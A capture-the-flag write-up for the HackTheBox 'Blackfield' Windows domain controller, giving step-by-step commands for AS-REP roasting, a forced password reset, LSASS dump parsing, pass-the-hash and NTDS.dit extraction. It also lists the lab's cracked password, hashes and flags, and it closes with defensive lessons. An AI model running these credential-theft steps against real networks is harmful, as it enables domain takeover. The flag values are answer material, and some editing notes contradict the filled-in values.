# 🏴 Blackfield — HackTheBox Writeup

> **Platform:** HackTheBox
> **Difficulty:** Hard
> **OS:** Windows Server — Active Directory Domain Controller
> **Author:** [Tanvir Ahmed](https://github.com/Tanvir-2) | [Portfolio](https://tanvirkarim.it)
> **Status:** ✅ Completed
> **Tags:** `Active Directory` `SMB` `AS-REP Roasting` `ForceChangePassword` `BloodHound` `LSASS Dump` `mimikatz` `Pass-the-Hash` `SeBackupPrivilege` `NTDS.dit` `Domain Compromise`

---

## 📋 Table of Contents

1. [Lab Overview](#lab-overview)
2. [Reconnaissance](#reconnaissance)
3. [SMB Enumeration — Building a User List](#smb-enumeration--building-a-user-list)
4. [AS-REP Roasting](#as-rep-roasting)
5. [RPC Enumeration & BloodHound](#rpc-enumeration--bloodhound)
6. [ForceChangePassword — Taking Over audit2020](#forcechangepassword--taking-over-audit2020)
7. [LSASS Dump → svc_backup](#lsass-dump--svc_backup)
8. [Initial Access — Pass-the-Hash](#initial-access--pass-the-hash)
9. [Privilege Escalation — SeBackupPrivilege → NTDS.dit](#privilege-escalation--sebackupprivilege--ntdsdit)
10. [Domain Admin](#domain-admin)
11. [Flags](#flags)
12. [Attack Chain](#-attack-chain)
13. [Skills Demonstrated](#-skills-demonstrated)
14. [Lessons Learned](#-lessons-learned)
15. [References](#references)
16. [Tools Used](#tools-used)

---

## 🏛️ Lab Overview

| Field | Details |
|-------|---------|
| **Target IP** | `10.129.229.17` |
| **Domain** | `blackfield.local` |
| **OS** | Windows Server — Active Directory Domain Controller |
| **Difficulty** | Hard |
| **Focus Areas** | SMB enumeration, AS-REP Roasting, ACL abuse, LSASS credential extraction, SeBackupPrivilege |

**Lab Summary:**
Blackfield is a hard-rated Active Directory box chaining five distinct techniques into a full domain compromise. An anonymously-readable SMB share leaks the domain user list, which feeds an **AS-REP Roast** that cracks the `support` account. BloodHound reveals `support` can force-change `audit2020`'s password; that account can read a **forensic share** containing an **LSASS memory dump**. Extracting the dump yields `svc_backup`'s NT hash (pass-the-hash for the user flag), and `svc_backup`'s membership in **Backup Operators** (`SeBackupPrivilege`) allows exfiltrating `NTDS.dit` to recover the Administrator hash.

---

## 🔍 Reconnaissance

### Port Scan

```bash
nmap -sC -sV -sS -A -T5 -p- -Pn 10.129.229.17
```

<img width="1342" height="774" alt="image" src="https://github.com/user-attachments/assets/1046f00b-c000-4c78-aed1-cc7a985fe7bc" />


The scan identifies a **Domain Controller** for `blackfield.local` — DNS, Kerberos, SMB, LDAP, and WinRM are exposed. Add the domain to `/etc/hosts`:

```bash
echo "10.129.229.17 blackfield.local" | sudo tee -a /etc/hosts
```

---

## 📂 SMB Enumeration — Building a User List

### List Shares

```bash
smbclient -L 10.129.229.17
```

<img width="719" height="323" alt="image" src="https://github.com/user-attachments/assets/9d4bf842-017d-4a4c-9566-4e3716ebe882" />


A non-default share, **`profiles$`**, is readable anonymously:

```bash
smbclient //10.129.229.17/profiles$
```

<img width="782" height="383" alt="image" src="https://github.com/user-attachments/assets/e6ed18e1-b747-4edb-b3c7-6fcc44390180" />


> **🎯 Key Finding:** The `profiles$` share contains one directory per domain user. Listing it yields a complete **username list** — the raw material for Kerberos attacks. Save the names to `blackuser.txt`.

---

## 🎟️ AS-REP Roasting

Accounts with Kerberos pre-authentication disabled will return an AS-REP encrypted with the user's key to *any* unauthenticated requester — a crackable hash. The user list was tested with Impacket's `GetNPUsers`:

```bash
impacket-GetNPUsers -dc-ip 10.129.229.17 blackfield.local/ -usersfile blackuser.txt > result.txt
grep -v 'Client not found in kerberos database' result.txt
```

<img width="1715" height="153" alt="image" src="https://github.com/user-attachments/assets/ed42ff26-cb4e-4688-ab2c-08ea93ba0f29" />


The **`support`** account has no pre-authentication set, yielding a `$krb5asrep$` hash. Crack it offline with John:

```bash
john hash.txt --wordlist=/usr/share/wordlists/rockyou.txt
```

<img width="1098" height="262" alt="image" src="https://github.com/user-attachments/assets/51912177-de6b-43fc-9058-e076dc53a705" />


```
support : #00^BlackKnight
```

---

## 🔗 RPC Enumeration & BloodHound

### Validate over RPC

```bash
rpcclient -U support%#00^BlackKnight 10.129.229.17
```

<img width="575" height="249" alt="image" src="https://github.com/user-attachments/assets/77fb17d5-4142-4127-ac7e-ef3f4297d6ca" />


### Map the Domain with BloodHound

```bash
bloodhound-python -u support -p '#00^BlackKnight' -d blackfield.local -ns 10.129.229.17 -c all
```

<img width="750" height="170" alt="image" src="https://github.com/user-attachments/assets/c7a183f3-03bc-4830-a520-596dda946ee9" />


Reviewing `support`'s **First Degree Object Control** in BloodHound reveals a powerful ACL: `support` holds **ForceChangePassword** over the **`audit2020`** account.

<img width="1522" height="522" alt="image" src="https://github.com/user-attachments/assets/7e24d436-5979-4337-9f70-c74ceff9ea17" />


> **🎯 Finding:** `support` can reset `audit2020`'s password without knowing the current one — a direct account takeover primitive exposed by a misconfigured ACL.

---

## 🔑 ForceChangePassword — Taking Over audit2020

Using `support`'s ForceChangePassword right, reset `audit2020`'s password via `rpcclient`:

```bash
rpcclient -U support%#00^BlackKnight 10.129.229.17
rpcclient $> setuserinfo2 audit2020 23 'Password@1'
```

<img width="512" height="63" alt="image" src="https://github.com/user-attachments/assets/a7d36549-5201-4642-bfdc-1780d158ac81" />


> **🎯 Finding:** `setuserinfo2 ... 23` sets a new NT password hash for the target. The attacker now controls `audit2020` with a known password.

---

## 🧠 LSASS Dump → svc_backup

With `audit2020`'s new credentials, a previously inaccessible **`forensic`** share becomes readable:

```bash
smbclient -U 'audit2020' //10.129.229.17/forensic
```

<img width="1076" height="693" alt="image" src="https://github.com/user-attachments/assets/dd334a06-7f3a-4570-9756-00f2c3bae5a0" />


Inside `memory_analysis` sits **`lsass.zip`** — a compressed LSASS process memory dump. Download and extract it:

```bash
# from the smbclient session
smb: \memory_analysis\> get lsass.zip

# locally
unzip lsass.zip      # -> lsass.DMP
```
<img width="1589" height="415" alt="image" src="https://github.com/user-attachments/assets/e727ffd6-0313-447d-b991-dffeb8e2c3ab" />

<img width="537" height="553" alt="image" src="https://github.com/user-attachments/assets/a88379c9-0dc0-4819-ad05-9377623865d3" />


### Extract Credentials from the Dump

LSASS memory holds cached NT hashes and Kerberos material. Parse the dump with mimikatz (or `pypykatz` on Linux):

```
mimikatz # sekurlsa::minidump lsass.DMP
mimikatz # sekurlsa::logonpasswords
```

```bash
# Linux alternative
pypykatz lsa minidump lsass.DMP
```

<img width="537" height="553" alt="image" src="https://github.com/user-attachments/assets/1b49be99-11b0-4090-ab24-d9c91f2e901b" />


The dump yields the NT hash for **`svc_backup`**:

```
svc_backup : 9658d1d1dcd9250115e2205d9f48400d
```

---

## 🚪 Initial Access — Pass-the-Hash

No cracking needed — replay the NT hash directly over WinRM:

```bash
evil-winrm -i 10.129.229.17 -u svc_backup -H 9658d1d1dcd9250115e2205d9f48400d
```

<img width="1139" height="264" alt="image" src="https://github.com/user-attachments/assets/52cfb08f-1b10-4783-92d4-0b3038aef21d" />


### User Flag

```powershell
C:\Users\svc_backup\Desktop> type user.txt
```

<img width="721" height="258" alt="image" src="https://github.com/user-attachments/assets/34755ebb-1be2-438a-ac68-db1d62951c74" />


```
user.txt: 3920bb317a0bef51027e2852be64b543
```

> **Note:** the flag value is in your screenshots rather than the exported text — drop the exact string in here before publishing.

---

## 🔺 Privilege Escalation — SeBackupPrivilege → NTDS.dit

Enumerating `svc_backup` shows membership in the **Backup Operators** group, which grants **`SeBackupPrivilege`** — the right to read *any* file on the system, bypassing ACLs. The goal: exfiltrate the AD database (`NTDS.dit`) and the SYSTEM hive, then dump every domain hash offline.

```powershell
whoami /priv    # SeBackupPrivilege: Enabled
```

<img width="722" height="262" alt="image" src="https://github.com/user-attachments/assets/90cc32b8-2122-42c4-bd01-6b33ac8e6d56" />


### Step 1 — Shadow-copy the system drive

`NTDS.dit` is locked while the DC runs, so create a shadow copy with `diskshadow`. Author a script (`raj.dsh`):

```
set context persistent nowriters
add volume c: alias raj
create
expose %raj% z:
```

Run it on the target:

```powershell
diskshadow /s tanvir.dsh
```

<img width="338" height="168" alt="image" src="https://github.com/user-attachments/assets/705f1e85-6715-4de5-90f3-1fa56f3ee75d" />

<img width="879" height="738" alt="image" src="https://github.com/user-attachments/assets/6490c472-a0ff-4bd3-81df-673072b83bd7" />


### Step 2 — Copy NTDS.dit from the shadow copy

Use `robocopy` with backup mode (`/b`), which leverages SeBackupPrivilege to read the locked file:

```powershell
robocopy /b z:\windows\ntds . ntds.dit
```

<img width="879" height="738" alt="image" src="https://github.com/user-attachments/assets/4acc0f46-fa93-4306-b924-17515b4a77e3" />


### Step 3 — Save the SYSTEM registry hive

The SYSTEM hive holds the boot key needed to decrypt `NTDS.dit`:

```powershell
reg save hklm\system C:\tmp\system
```

<img width="877" height="385" alt="image" src="https://github.com/user-attachments/assets/5c1031bb-aa4d-4dc2-9f41-b5df677fa303" />


### Step 4 — Exfiltrate both files

```powershell
# from the evil-winrm session
download ntds.dit
download system
```

<img width="877" height="385" alt="image" src="https://github.com/user-attachments/assets/b5329a1d-a03b-4b9c-a21e-85f4ad2f02d0" />
<img width="460" height="754" alt="image" src="https://github.com/user-attachments/assets/df891faa-0455-443e-805b-46b95900e4f5" />


---

## 👑 Domain Admin

With `ntds.dit` and the SYSTEM hive local, dump every domain hash offline with `secretsdump`:

```bash
impacket-secretsdump -ntds ntds.dit -system system LOCAL
```

<img width="788" height="309" alt="image" src="https://github.com/user-attachments/assets/f2652997-56f8-4a6c-aebb-22012b871769" />


The Administrator NT hash is recovered:

```
administrator : 184fb5e5178480be64824d4cd53b99ee
```

Replay it over WinRM for a Domain Admin shell (pass-the-hash):

```bash
evil-winrm -i 10.129.229.17 -u administrator -H 184fb5e5178480be64824d4cd53b99ee
```

<img width="1136" height="214" alt="image" src="https://github.com/user-attachments/assets/7f7161d4-ec23-45eb-a17a-570c2c06649b" />


> **🏆 Full domain compromise** — Administrator on the Domain Controller.

---

## 🚩 Flags

```powershell
C:\Users\Administrator\Desktop> type root.txt
```

<img width="775" height="261" alt="image" src="https://github.com/user-attachments/assets/35dc9585-b723-4f89-9a93-21343902c965" />


| Flag | Location | Value |
|------|----------|-------|
| **user.txt** | `C:\Users\svc_backup\Desktop\user.txt` | *(3920bb317a0bef51027e2852be64b543)* |
| **root.txt** | `C:\Users\Administrator\Desktop\root.txt` | *(4375a629c7c67c8e29db269060c955cb)* |

> **Note:** both flag values are in your screenshots rather than the exported text — fill them in from your own captures before publishing.

---

## 🗺️ Attack Chain

```
┌─────────────────────────────────────────────────────────────────────────┐
│                      BLACKFIELD — ATTACK CHAIN                         │
└─────────────────────────────────────────────────────────────────────────┘

[Attacker 10.10.x.x]
        │
        │ 1. Nmap → DC for blackfield.local (DNS, Kerberos, SMB, LDAP, WinRM)
        ▼
[SMB Enumeration]
        │
        │ 2. smbclient -L → profiles$ readable anonymously
        │ 3. profiles$ = one dir per user → build blackuser.txt
        ▼
[AS-REP Roasting]
        │
        │ 4. impacket-GetNPUsers -usersfile blackuser.txt
        │        → support has no pre-auth → $krb5asrep$ hash
        │ 5. john --wordlist=rockyou.txt → support : #00^BlackKnight
        ▼
[ACL Abuse — BloodHound]
        │
        │ 6. bloodhound-python → support has ForceChangePassword on audit2020  ⭐
        │ 7. rpcclient setuserinfo2 audit2020 23 'Password@1'
        ▼
[Forensic Share → LSASS]
        │
        │ 8. smbclient -U audit2020 //.../forensic → memory_analysis\lsass.zip
        │ 9. unzip → lsass.DMP ; mimikatz / pypykatz
        │        → svc_backup : 9658d1d1dcd9250115e2205d9f48400d
        ▼
[Initial Access — svc_backup (Pass-the-Hash)]
        │
        │ 10. evil-winrm -u svc_backup -H 9658...400d → user.txt
        │ 11. whoami /priv → SeBackupPrivilege (Backup Operators)  ⭐
        ▼
[Privesc — SeBackupPrivilege → NTDS.dit]
        │
        │ 12. diskshadow /s raj.dsh → shadow copy C: as Z:
        │ 13. robocopy /b z:\windows\ntds . ntds.dit
        │ 14. reg save hklm\system C:\tmp\system
        │ 15. download ntds.dit + system
        ▼
[Domain Admin]
        │
        │ 16. impacket-secretsdump -ntds ntds.dit -system system LOCAL
        │        → administrator : 184fb5e5178480be64824d4cd53b99ee
        │ 17. evil-winrm -u administrator -H 184f...99ee → root.txt
        ▼
[🏆 DOMAIN PWNED]
```

---

## 🛡️ Skills Demonstrated

| # | Skill | MITRE ATT&CK Technique | TTP ID |
|---|-------|------------------------|--------|
| 1 | Port scanning & DC identification | Network Service Discovery | T1046 |
| 2 | Anonymous SMB share enumeration | Network Share Discovery | T1135 |
| 3 | Username harvesting from a share | Account Discovery: Domain Account | T1087.002 |
| 4 | AS-REP Roasting | Steal or Forge Kerberos Tickets: AS-REP Roasting | T1558.004 |
| 5 | Offline hash cracking (John) | Brute Force: Password Cracking | T1110.002 |
| 6 | AD ACL mapping (BloodHound) | Permission Groups Discovery: Domain Groups | T1069.002 |
| 7 | ForceChangePassword ACL abuse | Account Manipulation | T1098 |
| 8 | LSASS memory credential extraction | OS Credential Dumping: LSASS Memory | T1003.001 |
| 9 | Pass-the-Hash over WinRM | Use Alternate Auth Material: Pass-the-Hash | T1550.002 |
| 10 | SeBackupPrivilege abuse | Abuse Elevation Control / File System Permissions | T1548 |
| 11 | NTDS.dit exfiltration via shadow copy | OS Credential Dumping: NTDS | T1003.003 |
| 12 | Offline hash extraction (secretsdump) | OS Credential Dumping | T1003 |

---

## 📚 Lessons Learned

### 🔴 Offensive Perspective

1. **Anonymous shares build your target list.** The `profiles$` share handed over every username on the domain. Always enumerate SMB with and without credentials — a readable share is often the first domino.

2. **AS-REP Roast the whole user list early.** Any account with pre-auth disabled leaks a crackable hash to an unauthenticated attacker. `GetNPUsers` across a discovered user list is a zero-cost check that frequently pays off — here it cracked `support`.

3. **BloodHound finds the non-obvious path.** `support` had no interesting shell access, but held `ForceChangePassword` over `audit2020`. ACL edges like ForceChangePassword, GenericAll, and WriteDACL are the real AD attack surface — always collect and review them.

4. **Forensic artifacts are credential stores.** An LSASS dump left on a share is equivalent to handing over live credentials. Always inspect "forensic," "backup," and "memory" shares — they hold exactly what an attacker wants.

5. **SeBackupPrivilege = read anything = Domain Admin.** Backup Operators can bypass file ACLs, shadow-copy the system drive, and exfiltrate `NTDS.dit`. It's one of the most reliable AD escalations — enumerate `whoami /priv` on every account.

### 🔵 Defensive Perspective

1. **Lock down anonymous SMB.** The `profiles$` share should never be anonymously readable. Restrict share and NTLM access, and disable null sessions so the user list cannot be harvested.

2. **Require Kerberos pre-authentication everywhere.** Audit for `DONT_REQ_PREAUTH` and remove it; it is almost never needed and directly enables AS-REP Roasting.

3. **Audit and minimize ACLs.** ForceChangePassword and similar rights between non-admin accounts are dangerous. Review BloodHound-style ACL paths regularly and remove unnecessary delegations.

4. **Never store LSASS dumps on reachable shares.** Memory dumps contain plaintext-equivalent credentials. Keep forensic artifacts encrypted, access-controlled, and off general file shares.

5. **Treat Backup Operators as Tier-0.** Minimize membership, monitor for `diskshadow`/`robocopy /b` of `ntds.dit`, and alert on shadow-copy creation on domain controllers.

### 🟡 Key Takeaways

- **Chained misconfigurations, not a single exploit** — Blackfield stacked anonymous SMB, AS-REP Roasting, ACL abuse, an exposed LSASS dump, and SeBackupPrivilege.
- **Hashes are credentials** — Pass-the-Hash moved from `svc_backup` to Administrator with no password ever cracked at those steps.
- **Privileged groups are escalation primitives** — both DnsAdmins (elsewhere) and Backup Operators turn a limited account into full domain control.
- **Enumeration is the whole game** — every pivot came from reading something that should not have been readable.

---

## 📎 References

| Resource | URL |
|----------|-----|
| SeBackupPrivilege escalation (ired.team) | https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges |
| Impacket | https://github.com/fortra/impacket |
| BloodHound | https://github.com/SpecterOps/BloodHound |
| pypykatz | https://github.com/skelsec/pypykatz |
| Evil-WinRM | https://github.com/Hackplayers/evil-winrm |
| MITRE ATT&CK — AS-REP Roasting | https://attack.mitre.org/techniques/T1558/004/ |
| MITRE ATT&CK — LSASS Memory | https://attack.mitre.org/techniques/T1003/001/ |
| MITRE ATT&CK — NTDS | https://attack.mitre.org/techniques/T1003/003/ |
| HackTheBox — Blackfield | https://www.hackthebox.com/ |

---

## 🧰 Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning and DC identification |
| `smbclient` | Share enumeration and username harvesting |
| `impacket-GetNPUsers` | AS-REP Roasting |
| `john` | Offline AS-REP hash cracking |
| `rpcclient` | RPC enumeration and ForceChangePassword (`setuserinfo2`) |
| `bloodhound-python` | AD ACL / attack-path mapping |
| `mimikatz` / `pypykatz` | LSASS dump credential extraction |
| `evil-winrm` | Pass-the-Hash WinRM shells |
| `diskshadow` / `robocopy` | Shadow copy and NTDS.dit exfiltration |
| `impacket-secretsdump` | Offline NTDS.dit hash dumping |

---

<div align="center">

**[⬅ Back to Portfolio](https://github.com/Tanvir-2) | [🌐 tanvirkarim.it](https://tanvirkarim.it)**

*Blackfield — HackTheBox | Hard | AD: AS-REP Roast → ForceChangePassword → LSASS → SeBackupPrivilege → NTDS.dit*

</div>
